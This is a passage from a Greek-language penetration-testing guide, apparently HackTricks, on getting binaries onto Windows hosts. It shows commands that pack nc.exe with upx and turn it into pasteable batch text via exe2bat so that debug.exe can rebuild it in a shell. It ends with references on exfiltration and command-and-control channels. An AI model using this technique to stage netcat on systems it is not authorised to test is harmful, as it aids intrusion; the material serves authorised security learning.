Το πρόγραμμα `debug.exe` όχι μόνο επιτρέπει την επιθεώρηση δυαδικών αρχείων, αλλά έχει επίσης τη **δυνατότητα να τα αναδημιουργεί από δεκαεξαδικά δεδομένα**. Αυτό σημαίνει ότι, παρέχοντας τα δεκαεξαδικά δεδομένα ενός δυαδικού αρχείου, το `debug.exe` μπορεί να δημιουργήσει το αρχείο. Ωστόσο, είναι σημαντικό να σημειωθεί ότι το debug.exe έχει **περιορισμό στη συναρμολόγηση αρχείων μεγέθους έως 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Στη συνέχεια, αντιγράψτε και επικολλήστε το κείμενο στο κέλυφος των Windows και θα δημιουργηθεί ένα αρχείο με όνομα nc.exe.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μεταφορά αρχείων στα Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` του Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Το Discord ως C2 και τα αποθηκευμένα στην cache στοιχεία που αφήνονται πίσω](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Εκτέλεση webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (αναλυτής cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Μεταφόρτωση αντικειμένων με προϋπογεγραμμένα URL - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Εκμετάλλευση της δυνατότητας Server Preferred Address του QUIC για την εκτέλεση επιθέσεων εξαγωγής δεδομένων](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Τεκμηρίωση του Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Έρευνα για τα RubyGems και RubyDoc](https://www.rubyhack.ai/)
- [13] [Έρευνα ασφάλειας της JFrog – Ανάλυση του GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API του RubyGems.org – Μέθοδοι gem και webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – Το ransomware 3AM πλήττει ευρωπαϊκά σχολεία](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
